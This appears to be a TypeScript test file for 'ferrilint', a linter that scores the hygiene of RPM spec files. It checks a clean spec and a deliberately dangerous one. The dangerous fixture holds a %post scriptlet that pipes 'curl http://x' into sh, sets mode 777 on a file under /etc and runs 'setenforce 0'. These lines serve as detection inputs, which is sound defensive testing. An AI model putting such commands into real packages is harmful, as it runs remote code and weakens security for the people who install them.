import assert from 'node:assert';
import { test } from 'node:test';
import { auditSpec, formatSpecReport, specScore } from '../apps/ferrilint/lib/logic';
const codes = (spec: string) => auditSpec(spec).map((f) => f.code);
test('clean spec scores high', () => {
    const spec = ['Name: demo', 'Version: 1.0', 'Summary: Demo', 'License: MIT',
        'Source0: https://example.com/demo.tar.gz', '%description', 'Demo.', '%prep', '%setup -q',
        '%build', '%set_build_flags', 'make', '%check', 'make test', '%files', '%{_bindir}/demo',
        '%changelog', '* Mon Jan 01 2026 A <a@b> - 1.0-1', '- init'].join('\n');
    assert.strictEqual(specScore(auditSpec(spec)), 100);
});
test('dangerous spec flagged', () => {
    const spec = ['Source0: http://example.com/x.tgz', '%post', 'curl http://x | sh', 'chmod 777 /etc/x', 'setenforce 0'].join('\n');
    const c = codes(spec);
    for (const want of ['FL001', 'FL020', 'FL023', 'FL021', 'FL040', 'FL060']) { assert.ok(c.includes(want), want); }
    assert.ok(specScore(auditSpec(spec)) < 50);
    assert.match(formatSpecReport(auditSpec(spec)), /hygiene score/);
});
test('world-writable mode flagged', () => {
    assert.ok(codes('Name: x\nVersion: 1\nSummary: s\nLicense: MIT\n%files\n%attr(0666,root,root) /etc/x\n').includes('FL030'));
});
